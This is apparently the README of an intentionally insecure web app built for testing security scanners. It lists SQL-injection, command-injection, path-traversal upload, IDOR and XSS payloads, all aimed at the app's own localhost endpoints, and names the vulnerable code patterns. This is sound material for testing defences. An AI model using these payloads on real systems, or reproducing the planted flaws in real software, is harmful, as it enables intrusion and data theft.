# ☠️ VulnApp — Intentionally Vulnerable Application

> **WARNING**: This app is INTENTIONALLY INSECURE.
> Run ONLY in an isolated/local environment. NEVER expose to the internet.

Built for testing SAST · DAST · Network scanning pipelines.

---

## 🚀 Quick Start

### Option A — Docker Compose (recommended)
```bash
docker-compose up --build
```
- Frontend → http://localhost:3000
- Backend  → http://localhost:5000

### Option B — Manual

**Backend**
```bash
cd backend
pip install -r requirements.txt
python app.py
# → http://localhost:5000
```

**Frontend**
```bash
cd frontend
npm install
npm run dev
# → http://localhost:3000
```

---

## 🔥 Vulnerabilities & Payloads

### 1. SQL Injection
**Endpoint**: `GET /api/users/search?q=`

| Payload | Effect |
|---------|--------|
| `' OR '1'='1` | Returns all users |
| `' UNION SELECT 1,username,password,email,role,secret FROM users--` | Dumps passwords & secrets |
| `' AND 1=2 UNION SELECT null,table_name,null,null,null,null FROM sqlite_master--` | Enumerates tables |
| `admin'--` | Bypasses password check |

**Login endpoint**: `POST /api/login`
```json
{ "username": "' OR '1'='1'--", "password": "anything" }
```

---

### 2. Command Injection
**Endpoint**: `POST /api/ping`

| Payload | Effect |
|---------|--------|
| `127.0.0.1; whoami` | Runs `whoami` |
| `127.0.0.1 && cat /etc/passwd` | Dumps passwd file |
| `127.0.0.1; ls -la /` | Lists root directory |
| `127.0.0.1 \| uname -a` | System info |
| `; cat /etc/hostname` | Container hostname |

**DNS endpoint**: `POST /api/dns-lookup`
```json
{ "domain": "google.com; id" }
```

---

### 3. Unrestricted File Upload
**Endpoint**: `POST /api/upload` (multipart/form-data)

| Attack | How |
|--------|-----|
| Upload any file type | Upload `.py`, `.sh`, `.exe` — no validation |
| Path traversal | Set filename = `../../backend/app.py` — overwrites source |
| No size limit | Upload a multi-GB file |

```bash
# Path traversal via curl
curl -F "file=@shell.py;filename=../../backend/app.py" http://localhost:5000/api/upload
```

---

### 4. IDOR (Insecure Direct Object Reference)
**Endpoints**: `GET /api/users/:id`, `GET /api/notes/:id`

No auth check — read any user's data:
```bash
curl http://localhost:5000/api/users/1   # admin secret
curl http://localhost:5000/api/users/2   # alice data
curl http://localhost:5000/api/notes/3   # bob's AWS key
```

---

### 5. Reflected XSS
**Endpoint**: `GET /api/greet?name=`
```
/api/greet?name=<script>alert('XSS')</script>
```

---

## 📡 API Reference

| Method | Path | Vulnerability |
|--------|------|---------------|
| GET | `/api/health` | None |
| GET | `/api/users/search?q=` | SQL Injection |
| POST | `/api/login` | SQL Injection / Auth Bypass |
| POST | `/api/ping` | Command Injection |
| POST | `/api/dns-lookup` | Command Injection |
| POST | `/api/upload` | Unrestricted File Upload |
| GET | `/api/uploads` | IDOR (lists all uploads) |
| GET | `/api/users/:id` | IDOR |
| GET | `/api/notes/:id` | IDOR |
| GET | `/api/greet?name=` | Reflected XSS |

---

## 🗄️ Database (SQLite)

Users seeded:
| ID | Username | Password | Role | Secret |
|----|----------|----------|------|--------|
| 1 | admin | admin123 | admin | FLAG{admin_secret_key} |
| 2 | alice | password1 | user | FLAG{alice_private_data} |
| 3 | bob | qwerty | user | FLAG{bob_sensitive_info} |
| 4 | charlie | letmein | user | FLAG{charlie_flag_here} |

---

## 🔍 For AWARE Scanning

**SAST** — point your source scanner at `backend/app.py`:
- SQL injection on lines with `f"SELECT ... {q}"`
- Command injection on lines with `shell=True`
- Path traversal on `os.path.join(UPLOAD_DIR, f.filename)`

**DAST** — target `http://localhost:5000`:
```
nmap -sV --script=vuln localhost
```

**Correlation** — SAST finds raw string interpolation in `app.py`,
DAST confirms exploit via `/api/users/search?q=' OR '1'='1`
